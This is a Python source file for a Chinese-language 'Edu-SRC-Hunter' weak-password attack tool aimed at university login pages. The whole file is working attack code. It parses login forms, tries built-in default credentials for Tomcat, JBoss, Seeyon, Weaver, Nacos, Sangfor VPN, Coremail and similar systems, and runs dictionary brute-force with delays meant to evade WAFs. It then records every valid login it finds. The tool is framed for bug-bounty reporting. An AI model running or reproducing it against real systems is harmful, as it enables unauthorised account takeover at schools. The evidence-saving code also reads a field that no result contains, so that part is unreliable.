#!/usr/bin/env python3
"""
Edu-SRC-Hunter Phase 4: 弱口令攻击 (Hunt)
功能：快速默认凭据测试 / 字典爆破 / 组件专项 / 单目标深度测试
用法：
  # 快速模式(推荐首选)
  python weakpass_attacker.py -f targets.txt -o results/ --mode quick

  # 字典爆破
  python weakpass_attacker.py -f targets.txt -o results/ --mode brute --tier 1

  # 单目标深度测试
  python weakpass_attacker.py -u "https://target.edu.cn/admin/login" -o results/ --mode full

  # 组件专项
  python weakpass_attacker.py -f targets.txt -o results/ --mode component --type tomcat

  # 自定义字典 + 延迟控制
  python weakpass_attacker.py -f targets.txt -o results/ \\
      --users dicts/users_edu.txt --pass dicts/pass_tier1.txt --delay 1500
"""

import argparse
import os
import sys
import time
import json
import re
import urllib3
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from copy import deepcopy

urllib3.disable_warnings()

try:
    import requests
except ImportError:
    print("[!] 缺少requests库, 请执行: pip install requests")
    sys.exit(1)

# ============================================================
# 配置区域 — 内置凭据库
# ============================================================

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
DICT_DIR = os.path.join(os.path.dirname(SCRIPT_DIR), "dictionaries")

# Quick模式: Top20 默认凭据(每个目标仅测试这些)
QUICK_CREDS = [
    ("admin", ""),
    ("admin", "admin"),
    ("admin", "123456"),
    ("admin", "admin123"),
    ("admin", "admin888"),
    ("admin", "password"),
    ("root", ""),
    ("root", "root"),
    ("root", "123456"),
    ("manager", "manager"),
    ("tomcat", "tomcat"),
    ("tomcat", "admin"),
    ("test", "test"),
    ("guest", "guest"),
    ("system", "system"),
    ("administrator", ""),
    ("demo", "demo"),
    ("111111", "111111"),
    ("666666", "666666"),
    ("888888", "888888"),
]

# 组件专项凭据库
COMPONENT_CREDS = {
    "tomcat": [
        ("tomcat", "tomcat"), ("tomcat", "admin"), ("tomcat", "s3cret"),
        ("tomcat", "tomcat123"), ("admin", "admin"), ("admin", ""),
        ("role1", "tomcat"), ("both", "manager"),
    ],
    "jboss": [
        ("admin", "admin"), ("manager", "manager"),
        ("jboss", "jboss"), ("root", "root"),
    ],
    "seeyon": [
        ("admin", ""), ("admin", "dse6BS34Ta"),
        ("admin", "Abe1@3456"), ("sysadmin", "1"),
    ],
    "weaver": [
        ("sysadmin", "1"), ("sa", "1"),
        ("administrator", ""), ("admin", "1"),
    ],
    "tongda": [
        ("admin", ""), ("admin", "123456"),
        ("admin", "admin888"), ("system", ""),
    ],
    "mysql": [
        ("root", ""), ("root", "root"),
        ("root", "mysql"), ("root", "123456"),
        ("root", "password"),
    ],
    "redis": [
        ("", ""),  # 无需认证
    ],
    "pma": [
        ("root", ""), ("root", "root"),
        ("root", "123456"), ("phpmyadmin", "phpmyadmin"),
    ],
    "nacos": [
        ("nacos", "nacos"),
    ],
    "cas": [
        ("casuser", "Mellon"), ("admin", "admin"),
        ("admin", ""),
    ],
    "vpn": [
        ("admin", "admin"), ("admin", "sangfor"),
    ],
    "jiaowu": [
        ("admin", ""), ("admin", "000000"),
        ("admin", "111111"), ("teacher", "123456"),
    ],
    "coremail": [
        ("admin", ""), ("coremail", "coremail"),
        ("admin", "admin"),
    ],
}

# 所有组件类型列表
ALL_COMPONENT_TYPES = list(COMPONENT_CREDS.keys())

# 登录成功判定关键词
SUCCESS_KEYWORDS = [
    "欢迎", "首页", "home", "index", "dashboard",
    "注销", "退出登录", "logout", "sign out",
    "管理后台", "系统首页", "控制台", "console",
]

# 登录失败判定关键词
FAIL_KEYWORDS = [
    "错误", "失败", "error", "fail", "invalid",
    "不存在", "不正确", "用户名或密码", "账号或密码",
    "验证码", "captcha", "login failed",
]

HEADERS_BASE = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8",
    "Content-Type": "application/x-www-form-urlencoded",
}

# ============================================================
# 核心函数: 表单分析与请求构造
# ============================================================


def analyze_login_form(url, timeout=10):
    """
    分析登录页面,提取:
    - form action URL
    - method (GET/POST)
    - username字段名
    - password字段名
    - 额外字段(csrf/token/captcha等)
    """
    result = {
        "action_url": url,
        "method": "POST",
        "username_field": "username",
        "password_field": "password",
        "extra_fields": {},
        "is_json": False,
        "content_type": "application/x-www-form-urlencoded",
    }

    try:
        r = requests.get(
            url,
            headers=HEADERS_BASE,
            timeout=timeout,
            allow_redirects=True,
            verify=False,
        )

        if r.status_code != 200:
            return result

        html = r.text.lower()

        # 检测是否为JSON API接口
        try:
            ct = r.headers.get("Content-Type", "")
            if "json" in ct:
                result["is_json"] = True
                result["content_type"] = "application/json"
        except Exception:
            pass

        # 提取form action
        action_match = re.search(r'<form[^>]*action=["\']([^"\']*)["\']', html, re.IGNORECASE)
        if action_match:
            action = action_match.group(1)
            if not action.startswith("http"):
                from urllib.parse import urljoin
                action = urljoin(url, action)
            result["action_url"] = action

        # 提取form method
        method_match = re.search(r'<form[^>]*method=["\'](\w+)["\']', html, re.IGNORECASE)
        if method_match:
            result["method"] = method_match.group(1).upper()

        # 提取username字段名
        username_patterns = [
            r'name=["\'](user[name]*|account|email|loginname|userid)["\']',
            r'placeholder=["\'].*?(用户|账号|邮箱|用户名).*?["\']',
        ]
        for pattern in username_patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                result["username_field"] = match.group(1)
                break

        # 提取password字段名
        pwd_match = re.search(r'name=["\'](passwd|pwd|password|pass|userpass)["\']', html, re.IGNORECASE)
        if pwd_match:
            result["password_field"] = pwd_match.group(1)

        # 提取额外隐藏字段(token/csrf等)
        hidden_pattern = r'<input[^>]*type=["\']hidden["\'][^>]*name=["\']([^"\']+)["\'][^>]*value=["\']([^"\']*)["\']'
        for match in re.finditer(hidden_pattern, html, re.IGNORECASE):
            field_name = match.group(1)
            field_value = match.group(2)
            if field_name.lower() not in ["username", "password", "passwd", "pwd"]:
                result["extra_fields"][field_name] = field_value

        return result

    except Exception as e:
        return result


def build_login_payload(form_info, username, password):
    """根据表单信息构建登录payload"""
    payload = deepcopy(form_info["extra_fields"])
    payload[form_info["username_field"]] = username
    payload[form_info["password_field"]] = password

    if form_info.get("is_json"):
        import json as _json
        return _json.dumps(payload), {"Content-Type": "application/json"}

    return payload, HEADERS_BASE


def attempt_login(form_info, username, password, timeout=10):
    """尝试单次登录"""
    payload, headers = build_login_payload(form_info, username, password)
    headers = {**HEADERS_BASE, **headers}
    action_url = form_info["action_url"]

    try:
        if form_info["method"] == "POST":
            r = requests.post(action_url, data=payload, headers=headers,
                              timeout=timeout, allow_redirects=True, verify=False)
        else:
            r = requests.get(action_url, params=payload, headers=headers,
                             timeout=timeout, allow_redirects=True, verify=False)

        response_text = r.text
        content_lower = response_text.lower()

        # 成功判定
        success_indicators = []
        fail_indicators = []

        for kw in SUCCESS_KEYWORDS:
            if kw in content_lower:
                success_indicators.append(kw)

        for kw in FAIL_KEYWORDS:
            if kw in content_lower:
                fail_indicators.append(kw)

        # Cookie下发是强成功信号
        has_cookie = bool(r.cookies)

        # 302跳转也是常见成功信号
        is_redirect = (r.status_code in [301, 302, 303, 307]) and \
                      len(r.history) > 0 and \
                      any(x in r.url.lower() for x in ["index", "home", "main", "dashboard"])

        # 综合判断
        is_success = (
            len(success_indicators) >= 2 or
            (has_cookie and len(fail_indicators) == 0) or
            is_redirect
        )

        return {
            "success": is_success,
            "status_code": r.status_code,
            "response_size": len(response_text),
            "final_url": r.url,
            "cookies": dict(r.cookies),
            "set_cookie_header": r.headers.get("Set-Cookie", ""),
            "location": r.headers.get("Location", ""),
            "success_keywords": success_indicators[:5],
            "fail_keywords": fail_indicators[:5],
            "response_preview": response_text[:500] if not is_success else "(登录成功,已截断)",
        }

    except Exception as e:
        return {
            "success": False,
            "status_code": 0,
            "error": str(e),
        }


# ============================================================
# 攻击模式实现
# ============================================================


def load_dictionary(path):
    """加载字典文件"""
    items = []
    if path and os.path.exists(path):
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    items.append(line)
    elif path:
        print(f"[!] 字典文件不存在: {path}")
    return items


def get_tier_passwords(tier):
    """获取指定层级的密码字典"""
    tier_map = {
        1: "pass_tier1.txt",
        2: "pass_tier2.txt",
        3: "pass_tier3.txt",
    }
    filename = tier_map.get(tier, "pass_tier1.txt")
    filepath = os.path.join(DICT_DIR, filename)
    passwords = load_dictionary(filepath)

    if not passwords:
        # 使用内置fallback
        if tier == 1:
            passwords = [
                "123456", "password", "123456789", "12345678", "12345",
                "1234567", "1234567890", "admin", "admin123", "admin888",
                "111111", "000000", "666666", "888888", "qwerty",
                "abc123", "", "test123", "welcome", "dragon",
            ]
        elif tier == 2:
            passwords = [
                "school", "edu2024", "campus", "university",
                "password123", "Admin@123", "Qwer1234", "Asdf1234",
                "P@ssw0rd", "test", "master", "letmein",
            ]

    return passwords


def mode_quick(target_urls, output_dir, threads=5, delay=1000):
    """快速模式: 用Top20默认凭据快速扫描"""
    print(f"\n{'='*60}")
    print("  模式: QUICK (快速默认凭据扫描)")
    print(f"  凭据数: {len(QUICK_CREDS)} 组")
    print(f"{'='*60}")

    successes = []

    for target_url in target_urls:
        print(f"\n[*] 扫描目标: {target_url}")

        # 分析登录表单
        form_info = analyze_login_form(target_url)
        print(f"    表单分析: POST -> {form_info['action_url']}")
        print(f"    用户名字段: {form_info['username_field']}")
        print(f"    密码字段:   {form_info['password_field']}")

        for username, password in QUICK_CREDS:
            result = attempt_login(form_info, username, password)

            status_icon = "[+]" if result["success"] else "[-]"
            cred_display = f"{username}/{(password if password else '(空)')}"
            print(f"    {status_icon} {cred_display:<25} "
                  f"-> HTTP {result['status_code']} "
                  f"({result['response_size']}B)")

            if result["success"]:
                entry = {
                    "target": target_url,
                    "url": form_info["action_url"],
                    "username": username,
                    "password": password,
                    "timestamp": datetime.now().isoformat(),
                    "evidence": result,
                    "mode": "quick",
                }
                successes.append(entry)

                print(f"    {'!'*20} 发现有效凭据! {'!'*20}")

            time.sleep(delay / 1000.0)  # 延迟避免触发WAF

    return successes


def mode_brute(target_urls, output_dir, tier=1, users_file=None, pass_file=None, threads=5, delay=1000):
    """字典爆破模式"""
    # 加载用户名和密码
    users = load_dictionary(users_file) if users_file else ["admin"]
    if not users:
        users_file_default = os.path.join(DICT_DIR, "users_edu.txt")
        users = load_dictionary(users_file_default)
    if not users:
        users = ["admin"]

    passwords = load_dictionary(pass_file) if pass_file else get_tier_passwords(tier)

    total_attempts = len(users) * len(passwords)

    print(f"\n{'='*60}")
    print(f"  模式: BRUTE (字典爆破)")
    print(f"  用户名字典: {len(users)} 个 ({users_file or '内置'})")
    print(f"  密码字典:   {len(passwords)} 个 (Tier{tier})")
    print(f"  总尝试数:   {total_attempts} 次")
    print(f"{'='*60}")

    successes = []

    for target_url in target_urls:
        print(f"\n[*] 爆破目标: {target_url}")

        form_info = analyze_login_form(target_url)
        print(f"    表单: {form_info['method']} -> {form_info['action_url']}")

        attempted = 0
        for user in users:
            for pwd in passwords:
                attempted += 1
                result = attempt_login(form_info, user, pwd)

                status_icon = "[+]" if result["success"] else "."
                cred_display = f"{user}/{(pwd if pwd else '(空)')}"
                print(f"    {status_icon} [{attempted}/{total_attempts}] {cred_display:<30} "
                      f"-> HTTP {result['status_code']}")

                if result["success"]:
                    entry = {
                        "target": target_url,
                        "url": form_info["action_url"],
                        "username": user,
                        "password": pwd,
                        "timestamp": datetime.now().isoformat(),
                        "evidence": result,
                        "mode": f"brute_tier{tier}",
                    }
                    successes.append(entry)
                    print(f"    {'!'*20} 发现有效凭据! {'!'*20}")

                time.sleep(delay / 1000.0)

    return successes


def mode_component(target_urls, output_dir, comp_type="all", threads=5, delay=1000):
    """组件专项模式"""
    if comp_type == "all":
        creds_to_use = COMPONENT_CREDS
    elif comp_type in COMPONENT_CREDS:
        creds_to_use = {comp_type: COMPONENT_CREDS[comp_type]}
    else:
        print(f"[!] 未知的组件类型: {comp_type}")
        print(f"    可用类型: {', '.join(ALL_COMPONENT_TYPES)}")
        return []

    total_creds = sum(len(v) for v in creds_to_use.values())

    print(f"\n{'='*60}")
    print(f"  模式: COMPONENT (组件专项)")
    print(f"  组件类型: {comp_type}")
    print(f"  凭据总数: {total_creds} 组")
    print(f"{'='*60}")

    successes = []

    for target_url in target_urls:
        print(f"\n[*] 测试目标: {target_url}")

        form_info = analyze_login_form(target_url)

        for ctype, creds in creds_to_use.items():
            print(f"\n    --- 组件: {ctype.upper()} ({len(creds)} 组凭据) ---")

            for username, password in creds:
                result = attempt_login(form_info, username, password)

                status_icon = "[+]" if result["success"] else "[-]"
                cred_display = f"{username}/{(password if password else '(空)')}"
                print(f"      {status_icon} {cred_display:<25} "
                      f"-> HTTP {result['status_code']} "
                      f"({result['response_size']}B)")

                if result["success"]:
                    entry = {
                        "target": target_url,
                        "url": form_info["action_url"],
                        "username": username,
                        "password": password,
                        "component_type": ctype,
                        "timestamp": datetime.now().isoformat(),
                        "evidence": result,
                        "mode": f"component_{ctype}",
                    }
                    successes.append(entry)
                    print(f"      {'!'*18} 发现有效凭据! {'!'*18}")

                time.sleep(delay / 1000.0)

    return successes


def mode_full(target_url, output_dir, threads=5, delay=1000):
    """完整模式: 对单个目标执行所有攻击"""
    print(f"\n{'='*60}")
    print(f"  模式: FULL (完整深度测试)")
    print(f"  目标: {target_url}")
    print(f"{'='*60}")

    all_successes = []

    # Step 1: Quick
    print("\n  >>> Stage 1/4: Quick 默认凭据 <<<")
    quick_results = mode_quick([target_url], output_dir, threads, delay)
    all_successes.extend(quick_results)

    if quick_results:
        print("\n  [*] Quick模式已发现凭据, 但继续执行后续阶段...")
    else:
        print("\n  [-] Quick模式未发现, 继续Brute...")

    # Step 2: Brute Tier 1
    print("\n  >>> Stage 2/4: Brute Tier1 <<<")
    brute_results = mode_brute([target_url], output_dir, tier=1, threads=threads, delay=delay)
    all_successes.extend(brute_results)

    # Step 3: Brute Tier 2
    if not all_successes:
        print("\n  >>> Stage 3/4: Brute Tier2 <<<")
        brute2_results = mode_brute([target_url], output_dir, tier=2, threads=threads, delay=delay)
        all_successes.extend(brute2_results)
    else:
        print("\n  [*] 已发现凭据, 跳过Tier2...")

    # Step 4: Component
    print("\n  >>> Stage 4/4: Component 专项 <<<")
    comp_results = mode_component([target_url], output_dir, comp_type="all", threads=threads, delay=delay)
    all_successes.extend(comp_results)

    return all_successes


# ============================================================
# 结果保存
# ============================================================


def save_attack_results(successes, output_dir):
    """保存攻击结果"""
    os.makedirs(output_dir, exist_ok=True)

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")

    # JSON完整结果
    json_path = os.path.join(output_dir, "successes.json")
    with open(json_path, "w", encoding="utf-8") as f:
        json.dump(successes, f, ensure_ascii=False, indent=2)

    # 可读摘要
    txt_path = os.path.join(output_dir, "successes.txt")
    with open(txt_path, "w", encoding="utf-8") as f:
        f.write("=" * 70 + "\n")
        f.write("  Edu-SRC-Hunter Phase 4: 弱口令攻击结果\n")
        f.write(f"  生成时间: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"  成功数量: {len(successes)}\n")
        f.write("=" * 70 + "\n\n")

        for i, entry in enumerate(successes, 1):
            f.write(f"--- 结果 #{i} ---\n")
            f.write(f"  目标URL : {entry['target']}\n")
            f.write(f"  登录URL : {entry['url']}\n")
            f.write(f"  用户名  : {entry['username']}\n")
            f.write(f"  密码    : {entry['password']}\n")
            f.write(f"  攻击模式: {entry.get('mode', 'unknown')}\n")
            f.write(f"  时间    : {entry['timestamp']}\n")

            evidence = entry.get("evidence", {})
            f.write(f"  HTTP状态: {evidence.get('status_code', 'N/A')}\n")
            f.write(f"  最终URL: {evidence.get('final_url', 'N/A')}\n")
            f.write(f"  Cookies: {list(evidence.get('cookies', {}).keys())}\n")
            f.write(f"  成功标志: {evidence.get('success_keywords', [])}\n")
            f.write("\n")

    # 证据目录
    evidence_dir = os.path.join(output_dir, "evidence")
    os.makedirs(evidence_dir, exist_ok=True)

    for i, entry in enumerate(successes):
        safe_name = re.sub(r'[^\w\-]', '_', entry['target'])[:50]
        req_path = os.path.join(evidence_dir, f"{i:02d}_{safe_name}_request.txt")
        resp_path = os.path.join(evidence_dir, f"{i:02d}_{safe_name}_response.txt")

        with open(req_path, "w", encoding="utf-8") as f:
            f.write(f"POST {entry['url']} HTTP/1.1\n")
            f.write(f"Host: {entry['url'].split('/')[2] if '://' in entry['url'] else 'unknown'}\n")
            f.write(f"Content-Type: application/x-www-form-urlencoded\n")
            f.write(f"\n{entry['username_field']}={entry['username']}&"
                     f"{entry['password_field']}={entry['password']}\n")

        evidence = entry.get("evidence", {})
        with open(resp_path, "w", encoding="utf-8") as f:
            f.write(f"HTTP/1.1 {evidence.get('status_code', '???')} OK\n")
            f.write(f"Set-Cookie: {evidence.get('set_cookie_header', '')}\n")
            f.write(f"Location: {evidence.get('location', '')}\n")
            f.write(f"\n{evidence.get('response_preview', '(无预览)')}\n")

    # 统计摘要
    summary = {
        "scan_time": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "total_successes": len(successes),
        "targets_hit": list(set(s["target"] for s in successes)),
        "credentials_found": [(s["username"], s["password"]) for s in successes],
        "modes_used": list(set(s.get("mode", "") for s in successes)),
    }

    summary_path = os.path.join(output_dir, "summary.json")
    with open(summary_path, "w", encoding="utf-8") as f:
        json.dump(summary, f, ensure_ascii=False, indent=2)

    # 输出摘要
    print(f"\n{'='*60}")
    print(f"  攻击完成!")
    print(f"{'='*60}")
    print(f"  成功登录: {len(successes)} 个")
    print(f"  结果文件:")
    print(f"    JSON:     {os.path.abspath(json_path)}")
    print(f"    摘要:     {os.path.abspath(txt_path)}")
    print(f"    证据目录: {os.path.abspath(evidence_dir)}")
    print(f"    统计:     {os.path.abspath(summary_path)}")

    if successes:
        print(f"\n  ★ 有效凭据汇总:")
        for i, entry in enumerate(successes, 1):
            print(f"    {i}. {entry['target']}")
            print(f"       凭据: {entry['username']} / {entry['password']}")
            print(f"       模式: {entry.get('mode', '?')}")

    print(f"\n[+] 下一步: 使用 report_generator.py 生成SRC报告")
    print(f"    python scripts/report_generator.py -i {os.path.abspath(json_path)} -o reports/")


# ============================================================
# 主流程
# ============================================================


def main():
    parser = argparse.ArgumentParser(
        description="Edu-SRC-Hunter Phase 4: 弱口令攻击",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
示例:
  # 快速模式(推荐首选)
  python weakpass_attacker.py -f targets.txt -o results/ --mode quick

  # 字典爆破
  python weakpass_attacker.py -f targets.txt -o results/ --mode brute --tier 1

  # 单目标深度
  python weakpass_attacker.py -u https://target.edu.cn/admin/login -o results/ --mode full

  # Tomcat专项
  python weakpass_attacker.py -f targets.txt -o results/ --mode component --type tomcat

  # 自定义字典
  python weakpass_attacker.py -f targets.txt -o results/ --users u.txt --pass p.txt
        """,
    )

    # 输入参数(二选一)
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("-f", "--file", help="目标文件(每行一个URL,来自Phase3的输出)")
    group.add_argument("-u", "--url", help="单个目标URL(Full模式)")

    parser.add_argument("-o", "--output", default="./attack_results/", help="输出目录")
    parser.add_argument("--mode", choices=["quick", "brute", "component", "full"],
                        default="quick", help="攻击模式 (默认: quick)")
    parser.add_argument("--tier", type=int, choices=[1, 2, 3], default=1,
                        help="字典层级(brute模式用, 默认: 1)")
    parser.add_argument("--type", default="all",
                        help="组件类型(component模式用, 如: tomcat/jboss/seeyon/all)")
    parser.add_argument("--users", default=None, help="自定义用户名字典路径")
    parser.add_argument("--pass", dest="pass_file", default=None, help="自定义密码字典路径")
    parser.add_argument("-t", "--threads", type=int, default=5, help="并发线程数 (默认: 5)")
    parser.add_argument("--delay", type=int, default=1000, help="请求间隔毫秒 (默认: 1000)")
    parser.add_argument("--timeout", type=int, default=10, help="请求超时秒数 (默认: 10)")

    args = parser.parse_args()

    print("=" * 60)
    print("  Edu-SRC-Hunter Phase 4: 弱口令攻击 (Hunt)")
    print("=" * 60)
    print(f"  开始时间 : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"  攻击模式 : {args.mode.upper()}")
    print(f"  输出目录 : {args.output}")
    print("=" * 60)

    start_time = time.time()
    successes = []

    # 加载目标
    target_urls = []
    if args.file:
        with open(args.file, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    target_urls.append(line)
        print(f"  目标数量: {len(target_urls)}")
    elif args.url:
        target_urls = [args.url]
        print(f"  目标URL : {args.url}")

    # 根据模式执行
    if args.mode == "quick":
        successes = mode_quick(target_urls, args.output, args.threads, args.delay)
    elif args.mode == "brute":
        successes = mode_brute(target_urls, args.output, tier=args.tier,
                                users_file=args.users, pass_file=args.pass_file,
                                threads=args.threads, delay=args.delay)
    elif args.mode == "component":
        successes = mode_component(target_urls, args.output, comp_type=args.type,
                                   threads=args.threads, delay=args.delay)
    elif args.mode == "full":
        if not args.url:
            print("[!] Full模式需要使用 -u 参数指定单个目标URL")
            sys.exit(1)
        successes = mode_full(args.url, args.output, args.threads, args.delay)

    # 保存结果
    save_attack_results(successes, args.output)

    elapsed = time.time() - start_time
    print(f"\n  总耗时: {elapsed:.1f} 秒")


if __name__ == "__main__":
    main()
